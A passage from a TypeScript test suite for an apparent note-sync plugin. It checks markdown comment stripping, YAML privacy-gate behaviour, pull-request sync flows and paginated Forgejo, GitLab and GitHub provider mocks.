			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// R32-1: deeply indented closing line (12 spaces) does not trigger code mode on closing line or follow-up
		{
			const input = [
				'1.  # Heading %%a',
				'            b%% tail %%secret1%%',
				'',
				'    para %%secret2%%',
			].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret1');
			expect(out.content).not.toContain('secret2');
		}

		// R32-1: unindented closing line actually exits list after heading, keeping subsequent indented code literal
		{
			const input = ['1.  # Heading %%a', 'b%% tail', '', '    indented %%keep%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).toContain('    indented %%keep%%');
		}

		// R32-1: back-to-back multi-line comments on closing line inside quoted list after heading
		{
			const input = [
				'> 1.  # Heading %%a',
				'>     b%% %%c',
				'>     d%% tail',
				'>',
				'>     para %%secret%%',
			].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// R32-2: bodyOnly prevents double frontmatter stripping when body starts with a horizontal rule
		{
			const note = [
				'---',
				'title: Issue Note',
				'---',
				'',
				'---',
				'%%secret%%',
				'',
				'See [[guides/Install Guide|Install]].',
				'',
				'---',
			].join('\n');
			const bodyWithoutFm = stripLeadingFrontmatter(note);
			const out = transformMarkdownOutbound(bodyWithoutFm, {
				profile: 'github-commonmark',
				noteRelativePath: 'notes/issue.md',
				assetRemoteDir: 'assets',
				bodyOnly: true,
			});
			expect(out.content).not.toContain('secret');
			expect(out.content).toContain('[Install](../guides/Install%20Guide.md)');
		}
	});

	it('Round-33 33B-L1, 33B-L2, 33A-Low-1 & 33A-Nit-1: prevents pull-only rename masking local edits, fails closed on multi-line/tagged YAML privacy keys, tracks closing-line containers, and preserves container prefixes on emitted tails', async () => {
		// 33B-L1: pull-only rename of a locally modified file must not pair pull-delete + pull-create into pull-rename
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const baseText = '# Original v1\n';
			const localEdit = '# Locally edited v1\n';
			const baseSha = await p.seedRemoteFile('main', 'B.md', baseText, 'commit-rename-1');
			await v.writeBinary('Notes/A.md', utf8ToBytes(localEdit));
			const { mapping, target } = makeMapping({ direction: 'pull-only' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'commit-0',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'A.md': {
						path: 'A.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T16:35:00Z'),
			});
			const dry = await eng.computeDryRun(mapping, target);
			expect(dry.plan.operations.find((o) => o.kind === 'pull-rename')).toBeUndefined();
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('synced');
			expect(bytesToUtf8(await v.readBinary('Notes/B.md'))).toBe(baseText);
			expect(v.fileExists('Notes/A.md')).toBe(false);
			const nextDry = await eng.computeDryRun(mapping, target);
			expect(nextDry.plan.operations.find((o) => o.path === 'B.md')?.kind).toBe('unchanged');
		}

		// 33B-L2: multi-line and tagged/anchored/block-scalar YAML on private or excludeFrontmatterKey fails closed without false blocks on normal Obsidian lists
		{
			const blockedCases = [
				'---\nprivate:\n  true\n---\nSecret body',
				'---\nsync:\n  false\n---\nSecret body',
				'---\nprivate:\ntrue\n---\nSecret body',
				'---\nprivate: !!bool true\n---\nSecret body',
				'---\nprivate: &p true\n---\nSecret body',
				'---\nprivate: |\n  true\n---\nSecret body',
				'---\nprivate: >\n  true\n---\nSecret body',
			];
			for (const doc of blockedCases) {
				const gate = evaluatePrivacyGate('note.md', doc, DEFAULT_PRIVACY_GATE);
				expect(gate.allowed).toBe(false);
			}
			const customKeyBlocked = evaluatePrivacyGate('note.md', '---\ncustom_sync:\n  false\n---\nBody', {
				...DEFAULT_PRIVACY_GATE,
				excludeFrontmatterKey: 'custom_sync',
			});
			expect(customKeyBlocked.allowed).toBe(false);

			// Normal Obsidian frontmatter lists and empty properties remain allowed, except an empty "private"
			const normalObsidian = [
				'---',
				'title: Normal Note',
				'tags:',
				'  - work',
				'  - obsidian',
				'aliases:',
				'- Alias One',
				'empty_key:',
				'sync:',
				'---',
				'Public body',
			].join('\n');
			expect(evaluatePrivacyGate('note.md', normalObsidian, DEFAULT_PRIVACY_GATE).allowed).toBe(true);
		}

		// 33A-Low-1 & 33A-Nit-1: containers opened on closing lines of multi-line comments (Branches 2, 3, 4) and preserved container prefix on emitted tails
		{
			const branch4Quote = ['# Heading %% start', '> end %% tail', '>     %%secret%%'].join('\n');
			const outB4 = transformMarkdownOutbound(branch4Quote, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB4.content).not.toContain('secret');

			const branch3Quote = ['# Heading', '%% start', '> end %% tail', '>     %%secret%%'].join('\n');
			const outB3 = transformMarkdownOutbound(branch3Quote, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB3.content).not.toContain('secret');

			const branch2Quote = ['# Heading %% start', '> end %%', '>     %%secret%%'].join('\n');
			const outB2Q = transformMarkdownOutbound(branch2Quote, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB2Q.content).not.toContain('secret');

			const branch2List = ['# Heading %% start', '- end %%', '', '    %%secret%%'].join('\n');
			const outB2L = transformMarkdownOutbound(branch2List, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB2L.content).not.toContain('secret');

			// 33A-Nit-1: emitted tail inside an already-open blockquote retains its `> ` prefix
			const nit1Quote = ['> # H %% a', '> b %% tail'].join('\n');
			const outNit1 = transformMarkdownOutbound(nit1Quote, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outNit1.content).toBe('> # H\n> tail');
		}
	});

	it('Round-34 34A/34B/34C: replays multi-line comment interiors, hardens YAML root keys, fixes PR mode retry/withdrawal/conflict reuse, hardens base fallback & diff preview, and fixes provider pagination/fork-PR/mode/symlink bugs', async () => {
		// 34A-Low-1 & 34A-Nit-4: multi-line comment interior lines (blank + 2., interior - item) and chained comment exiting quote
		{
			const caseA = ['%% draft', '', '2. hidden %%', '', '     %% secret %%'].join('\n');
			const outA = transformMarkdownOutbound(caseA, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outA.content).not.toContain('secret');

			const caseB = ['%% draft', '- item', '  note %%', '', '     %% secret %%'].join('\n');
			const outB = transformMarkdownOutbound(caseB, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB.content).not.toContain('secret');

			const chainedExit = ['> # H %% a', '> b %% %% c', '- d %% tail'].join('\n');
			const outChain = transformMarkdownOutbound(chainedExit, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outChain.content).toBe('> # H\ntail');
		}

		// 34A-Nit-3: explicit/tagged YAML root keys fail closed
		{
			for (const doc of [
				'---\n? private\n: true\n---\nSecret',
				'---\n!!str private: true\n---\nSecret',
				'---\n&a private: true\n---\nSecret',
			]) {
				expect(evaluatePrivacyGate('note.md', doc, DEFAULT_PRIVACY_GATE).allowed).toBe(false);
			}
		}

		// 34B-M1: PR-mode retry opens PR after an earlier ensurePullRequest failure even when draft branch is up to date
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/doc.md', utf8ToBytes('# Hello PR'));
			const p = new MockProvider();
			p.failOnPullRequest = true;
			const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T17:00:00Z'),
			});
			const first = await eng.executeSync(mapping, target);
			expect(first.status).toBe('error');
			p.failOnPullRequest = false;
			const retry = await eng.executeSync(mapping, target);
			expect(retry.status).toBe('synced');
			expect(retry.pullRequest?.number).toBe(1);
			const third = await eng.executeSync(mapping, target);
			expect(third.status).toBe('noop');
			expect(p.prCallCount).toBe(2);
		}

		// 34B-M2: PR-mode withdrawal removes locally deleted draft-only notes and restores reverted notes on draft branch
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const origSha = await p.seedRemoteFile('main', 'existing.md', '# Base v0\n', 'remote-base-1');
			await v.writeBinary('Notes/existing.md', utf8ToBytes('# Edited v1\n'));
			await v.writeBinary('Notes/draft-only.md', utf8ToBytes('# Temporary draft\n'));
			const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'remote-base-1',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'existing.md': {
						path: 'existing.md',
						localBlobSha: origSha,
						remoteBlobSha: origSha,
						baseBlobSha: origSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T17:01:00Z'),
			});
			const pushRes = await eng.executeSync(mapping, target);
			expect(pushRes.status).toBe('synced');
			const draftBranch = 'gitweave/sync-notes';
			expect(p.branches.get(draftBranch)?.files.has('draft-only.md')).toBe(true);
			expect(bytesToUtf8(p.branches.get(draftBranch)?.files.get('existing.md')?.bytes ?? new Uint8Array())).toBe(
				'# Edited v1\n',
			);

			// Now delete draft-only.md locally and revert existing.md back to base
			await v.trashFile('Notes/draft-only.md');
			await v.writeBinary('Notes/existing.md', utf8ToBytes('# Base v0\n'));
			const withdrawRes = await eng.executeSync(mapping, target);
			expect(withdrawRes.status).toBe('synced');
			expect(p.branches.get(draftBranch)?.files.has('draft-only.md')).toBe(false);
			expect(bytesToUtf8(p.branches.get(draftBranch)?.files.get('existing.md')?.bytes ?? new Uint8Array())).toBe(
				'# Base v0\n',
			);
		}

		// 34B-M3: PR-mode resolved text conflict does not re-prompt on subsequent syncs before PR merges
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const baseSha = await p.seedRemoteFile('main', 'conflict.md', 'line 1\nbase\n', 'c-0');
			const remoteSha = await p.seedRemoteFile('main', 'conflict.md', 'line 1\nremote-v2\n', 'c-1');
			const localBytes = utf8ToBytes('line 1\nlocal-v1\n');
			const localRawSha = await gitBlobSha1Hex(localBytes);
			await v.writeBinary('Notes/conflict.md', localBytes);
			const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-0',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'conflict.md': {
						path: 'conflict.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T17:02:00Z'),
			});
			const first = await eng.executeSync(mapping, target, {
				resolvedConflicts: {
					'conflict.md': {
						kind: 'use-local',
						expectedLocalRawSha: localRawSha,
						expectedRemoteBlobSha: remoteSha,
					},
				},
			});
			expect(first.status).toBe('synced');
			// Add an unrelated file; second sync must not re-prompt on conflict.md
			await v.writeBinary('Notes/sibling.md', utf8ToBytes('# Sibling note'));
			const second = await eng.executeSync(mapping, target);
			expect(second.status).toBe('synced');
			expect(second.conflicts).toEqual([]);
		}

		// 34B-L1: failed base blob download routes to conflict instead of silently auto-merging an emptied local note
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const missingBaseSha = await gitBlobSha1Hex(utf8ToBytes('original base content'));
			await p.seedRemoteFile('main', 'empty-test.md', 'remote updated content', 'c-remote-2');
			await v.writeBinary('Notes/empty-test.md', utf8ToBytes(''));
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-base-1',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'empty-test.md': {
						path: 'empty-test.md',
						localBlobSha: missingBaseSha,
						remoteBlobSha: missingBaseSha,
						baseBlobSha: missingBaseSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('needs-conflict-resolution');
		}

		// 34B-L2: previewOperationDiff hides stripped private blocks on push, flags binary files, and diffs renames against previousPath
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'doc.md', '# Title\nPublic\n', 'c-1');
			await v.writeBinary('Notes/doc.md', utf8ToBytes('# Title\n%%private\nTOP_SECRET\n%%\nPublic\nUpdated\n'));
			await v.writeBinary('Notes/pic.bin', new Uint8Array([0x00, 0xff, 0x10, 0x20]));
			const oldSha = await p.seedRemoteFile('main', 'old.md', 'Same line\n', 'c-1');
			await v.writeBinary('Notes/new.md', utf8ToBytes('Same line\n'));
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-1',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'old.md': {
						path: 'old.md',
						localBlobSha: oldSha,
						remoteBlobSha: oldSha,
						baseBlobSha: oldSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: () => Promise.resolve(),
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const ctx = await eng.computeDryRun(mapping, target);
			const pushOp = ctx.plan.operations.find((o) => o.path === 'doc.md');
			expect(pushOp).toBeDefined();
			const docDiff = await eng.previewOperationDiff(mapping, target, ctx, pushOp!);
			expect(docDiff.lines.some((l) => l.text.includes('TOP_SECRET'))).toBe(false);
			const binOp = ctx.plan.operations.find((o) => o.path === 'pic.bin');
			expect(binOp).toBeDefined();
			const binDiff = await eng.previewOperationDiff(mapping, target, ctx, binOp!);
			expect(binDiff.isBinary).toBe(true);
			const renameOp = ctx.plan.operations.find((o) => o.kind === 'push-rename' && o.path === 'new.md');
			expect(renameOp).toBeDefined();
			const renameDiff = await eng.previewOperationDiff(mapping, target, ctx, renameOp!);
			expect(renameDiff.identical).toBe(true);
		}

		// 34C-H1, 34C-M2, 34C-L4, 34C-N1: Forgejo paginated recursive tree, fork PR rejection, picker pagination, and missing content throw
		{
			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					const page = new URL(req.url).searchParams.get('page');
					if (req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'fj-c1' } }));
					}
					if (req.url.includes('/git/trees/fj-c1') && page === '1') {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 't1',
								truncated: true,
								tree: [{ path: 'a.md', sha: 'sa', size: 1, type: 'blob', mode: '100644' }],
							}),
						);
					}
					if (req.url.includes('/git/trees/fj-c1') && page === '2') {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 't1',
								truncated: false,
								tree: [{ path: 'b.md', sha: 'sb', size: 2, type: 'blob', mode: '100755' }],
							}),
						);
					}
					if ((req.method ?? 'GET') === 'GET' && req.url.includes('/pulls?')) {
						return Promise.resolve(
							jsonResponse(200, [
								{
									number: 404,
									html_url: 'https://git.example.com/posido/vault/pulls/404',
									title: 'Attacker Fork PR',
									head: { ref: 'gitweave/sync-notes', repo_id: 999 },
									base: { ref: 'main', repo_id: 1 },
								},
							]),
						);
					}
					if (req.method === 'POST' && req.url.endsWith('/pulls')) {
						return Promise.resolve(
							jsonResponse(201, {
								number: 2,
								html_url: 'https://git.example.com/posido/vault/pulls/2',
								title: 'Real PR',
								head: { ref: 'gitweave/sync-notes', repo_id: 1 },
								base: { ref: 'main', repo_id: 1 },
							}),
						);
					}
					if (req.url.includes('/user/repos?') && page === '1') {
						const batch = Array.from({ length: 50 }, (_, idx) => ({
							name: `r${idx}`,
							full_name: `posido/r${idx}`,
							default_branch: 'main',
							private: true,
							owner: { login: 'posido' },
						}));
						return Promise.resolve(jsonResponse(200, batch, { 'X-HasMore': 'true' }));
					}
					if (req.url.includes('/user/repos?') && page === '2') {
						return Promise.resolve(
							jsonResponse(
								200,
								[{ name: 'r50', full_name: 'posido/r50', default_branch: 'main', private: true, owner: { login: 'posido' } }],
								{ 'X-HasMore': 'false' },
							),
						);
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const tree = await fj.getBranchHeadTree('posido', 'vault', 'main');
			expect(tree.entries.map((e) => e.path)).toEqual(['a.md', 'b.md']);
			const pr = await fj.ensurePullRequest({
				owner: 'posido',
				repo: 'vault',
				headBranch: 'gitweave/sync-notes',
				baseBranch: 'main',
				title: 'Real PR',
				body: 'Body',
			});
			expect(pr.number).toBe(2);
			expect(pr.created).toBe(true);
			const repos = await fj.listRepositories();
			expect(repos).toHaveLength(51);
			await expect(
				fj.commitAtomicBatch({
					owner: 'posido',
					repo: 'vault',
					baseBranch: 'main',
					targetBranch: 'main',
					createBranchIfMissing: false,
					baseCommitSha: null,
					baseTreeSha: null,
					message: 'Missing content',
					changes: [{ operation: 'rename', path: 'b.md', previousPath: 'a.md', existingSha: 'sa' }],
				}),
			).rejects.toThrow(/Missing blob content/);
		}

		// 34C-M1, 34C-M2, 34C-L1, 34C-L3: GitLab missing/invalid x-next-page, fork MR rejection, exact full_path namespace, paginated commit diffs
		{
			const gl = new GitLabProvider({
				apiBaseUrl: 'https://gitlab.com/api/v4',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					const page = new URL(req.url).searchParams.get('page');
					if (req.url.includes('/repository/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'gl-c1' } }));
					}
					if (req.url.includes('/repository/tree?ref=gl-bad')) {
						return Promise.resolve(
							jsonResponse(200, [{ id: 's1', path: 'x.md', type: 'blob' }], { 'x-next-page': '1' }),
						);
					}
					if (req.url.includes('/repository/tree?') && page === '1') {
						const p1 = Array.from({ length: 100 }, (_, idx) => ({
							id: `sha-${idx}`,
							path: `f${idx}.md`,
							type: 'blob',
							mode: '100644',
						}));
						// Header stripped by reverse proxy: must advance to page=2
						return Promise.resolve(jsonResponse(200, p1, {}));
					}
					if (req.url.includes('/repository/tree?') && page === '2') {
						return Promise.resolve(
							jsonResponse(200, [{ id: 'sha-100', path: 'f100.md', type: 'blob', mode: '100644' }], {}),
						);
					}
					if (req.url.includes('/repository/branches/bad')) {
						return Promise.resolve(jsonResponse(200, { name: 'bad', commit: { id: 'gl-bad' } }));
					}
					if ((req.method ?? 'GET') === 'GET' && req.url.includes('/merge_requests?')) {
						return Promise.resolve(
							jsonResponse(200, [
								{
									iid: 88,
									web_url: 'https://gitlab.com/posido/vault/-/merge_requests/88',
									title: 'Fork MR',
									source_branch: 'gitweave/sync-notes',
									source_project_id: 999,
									target_project_id: 1,
								},
							]),
						);
					}
					if (req.method === 'POST' && req.url.endsWith('/merge_requests')) {
						return Promise.resolve(
							jsonResponse(201, {
								iid: 3,
								web_url: 'https://gitlab.com/posido/vault/-/merge_requests/3',
								title: 'Own MR',
								source_branch: 'gitweave/sync-notes',
								source_project_id: 1,
								target_project_id: 1,
							}),
						);
					}
					if (req.url.endsWith('/user')) {
						return Promise.resolve(jsonResponse(200, { username: 'posido' }));
					}
					if (req.url.endsWith('/namespaces/acme')) {
						return Promise.resolve(jsonResponse(200, { id: 20, path: 'acme', full_path: 'acme' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/projects')) {
						const body = parseJsonBody(req.body);
						return Promise.resolve(
							jsonResponse(201, {
								path: 'notes',
								path_with_namespace: body.namespace_id === 20 ? 'acme/notes' : 'client/acme/notes',
								default_branch: 'main',
								visibility: 'private',
								namespace: { full_path: body.namespace_id === 20 ? 'acme' : 'client/acme' },
							}),
						);
					}
					if (req.url.includes('/repository/commits?')) {
						return Promise.resolve(
							jsonResponse(200, [{ id: 'c1', short_id: 'c1', title: 'Big commit', author_name: 'posido' }]),
						);
					}
					if (req.url.includes('/commits/c1/diff?') && page === '1') {
						return Promise.resolve(
							jsonResponse(200, [{ old_path: 'a.md', new_path: 'a.md', new_file: true }], { 'x-next-page': '2' }),
						);
					}
					if (req.url.includes('/commits/c1/diff?') && page === '2') {
						return Promise.resolve(
							jsonResponse(200, [{ old_path: 'b.md', new_path: 'b.md', new_file: true }], { 'x-next-page': '' }),
						);
					}
					return Promise.reject(new Error(`Unexpected GitLab call: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const glTree = await gl.getBranchHeadTree('posido', 'vault', 'main');
			expect(glTree.entries).toHaveLength(101);
			await expect(gl.getBranchHeadTree('posido', 'vault', 'bad')).rejects.toThrow(/x-next-page/i);
			const mr = await gl.ensurePullRequest({
				owner: 'posido',
				repo: 'vault',
				headBranch: 'gitweave/sync-notes',
				baseBranch: 'main',
				title: 'Own MR',
				body: 'Body',
			});
			expect(mr.number).toBe(3);
			expect(mr.created).toBe(true);
			const createdRepo = await gl.createRepository({ owner: 'acme', name: 'notes', isPrivate: true });
			expect(createdRepo.fullName).toBe('acme/notes');
			const commits = await gl.listRecentBranchCommits('posido', 'vault', 'main', { verifySignatures: false });
			expect(commits[0]?.files.map((f) => f.path)).toEqual(['a.md', 'b.md']);
		}

		// 34C-L2: GitHub preserves 100755 executable mode on updates and withholds 120000 symlinks safely
		{
			const capturedTrees: Array<Array<{ path: string; mode: string; sha: string | null }>> = [];
			const gh = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/git/ref/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'c-1' } }));
					}
					if (req.url.includes('/git/commits/c-1')) {
						return Promise.resolve(jsonResponse(200, { sha: 'c-1', tree: { sha: 't-1' } }));
					}
					if (req.url.includes('/git/trees/t-1?recursive=1')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 't-1',
								truncated: false,
								tree: [
									{ path: 'run.sh', sha: 'sha-sh', size: 10, type: 'blob', mode: '100755' },
									{ path: 'link.md', sha: 'sha-link', size: 6, type: 'blob', mode: '120000' },
								],
							}),
						);
					}
					if (req.method === 'POST' && req.url.endsWith('/git/blobs')) {
						return Promise.resolve(jsonResponse(201, { sha: 'sha-new' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/git/trees')) {
						const body = parseJsonBody(req.body);
						capturedTrees.push(body.tree as Array<{ path: string; mode: string; sha: string | null }>);
						return Promise.resolve(jsonResponse(201, { sha: 't-2' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/git/commits')) {
						return Promise.resolve(jsonResponse(201, { sha: 'c-2' }));
					}
					if (req.method === 'PATCH' && req.url.includes('/git/refs/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'c-2' } }));
					}
					return Promise.reject(new Error(`Unexpected GitHub call: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const tree = await gh.getBranchHeadTree('posido', 'vault', 'main');
			expect(tree.entries.find((e) => e.path === 'run.sh')?.mode).toBe('100755');
			expect(tree.entries.find((e) => e.path === 'link.md')?.mode).toBe('120000');

			await gh.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'c-1',
				baseTreeSha: 't-1',
				message: 'Preserve exec mode',
				changes: [{ operation: 'update', path: 'run.sh', content: utf8ToBytes('#!/bin/sh\n'), mode: '100755' }],
			});
			expect(capturedTrees[0]?.[0]?.mode).toBe('100755');

			// Engine withholds 120000 symlink without pulling, deleting, or overwriting it
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'sym.md', 'target.md', 'c-sym', '120000');
			const runShSha = await p.seedRemoteFile('main', 'run.sh', '#!/bin/sh\necho old\n', 'c-sym', '100755');
			await v.writeBinary('Notes/run.sh', utf8ToBytes('#!/bin/sh\necho new\n'));
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-sym',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'run.sh': {
						path: 'run.sh',
						localBlobSha: runShSha,
						remoteBlobSha: runShSha,
						baseBlobSha: runShSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const dry = await eng.computeDryRun(mapping, target);
			expect(dry.plan.operations.find((o) => o.path === 'sym.md')).toBeUndefined();
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('synced');
			expect(v.fileExists('Notes/sym.md')).toBe(false);
			expect(p.commitCalls[0]?.changes.find((c) => c.path === 'run.sh')?.mode).toBe('100755');
		}
	});

	it('Round-35 35A/35B/35C: omits hidden comment containers from tails, fails closed on escaped quoted YAML keys, fixes PR rename undo/E2EE merge/pending-PR/exec-mode, and hardens provider pagination & tree guards', async () => {
		// 35A-Low-1: hidden list/quote frames opened inside multi-line comment interiors never indent visible tails into code blocks
		{
			const opts = {
				profile: 'github-commonmark' as const,
				noteRelativePath: 'doc.md',
				assetRemoteDir: 'assets',
				stripComments: true,
			};
			const topLevel = transformMarkdownOutbound('%% TODO\n- item\n  - sub\n    note %% See [[Note]] ![[pic.png]]', opts);
			expect(topLevel.content.startsWith('See ')).toBe(true);
			expect(topLevel.rewrittenLinks).toBe(1);
			expect(topLevel.referencedAssets).toEqual(['pic.png']);

			const chained = transformMarkdownOutbound('%% first\n- item\n  - sub %% %% second\n    note %% See [[Note]]', opts);
			expect(chained.content.startsWith('See ')).toBe(true);
			expect(chained.rewrittenLinks).toBe(1);

			const headingBranch4 = transformMarkdownOutbound('# Heading %% TODO\n- item\n  - sub\n    note %% See [[Note]]', opts);
			expect(headingBranch4.content.split('\n')[1]?.startsWith('See ')).toBe(true);
			expect(headingBranch4.rewrittenLinks).toBe(1);

			const visibleOuterList = transformMarkdownOutbound('- outer\n  %% TODO\n  - sub\n    note %% See [[Note]]', opts);
			expect(visibleOuterList.content.split('\n')[1]?.startsWith('  See ')).toBe(true);
			expect(visibleOuterList.rewrittenLinks).toBe(1);

			const visibleOuterQuote = transformMarkdownOutbound('> Quote\n%% TODO\n> - item\n>   - sub\n>     note %% See [[Note]]', opts);
			expect(visibleOuterQuote.content.split('\n')[1]?.startsWith('> See ')).toBe(true);
			expect(visibleOuterQuote.rewrittenLinks).toBe(1);

			const hiddenQuote = transformMarkdownOutbound('%% TODO\n> hidden quote\n> still hidden %% See [[Note]]', opts);
			expect(hiddenQuote.content.startsWith('See ')).toBe(true);
			expect(hiddenQuote.rewrittenLinks).toBe(1);
		}

		// 35A-Nit-1: backslash-escaped or malformed quoted YAML root keys fail closed while normal quoted keys work
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true };
			expect(evaluatePrivacyGate('n.md', '---\n"priv\\u0061te": true\n---\nSecret', gate).allowed).toBe(false);
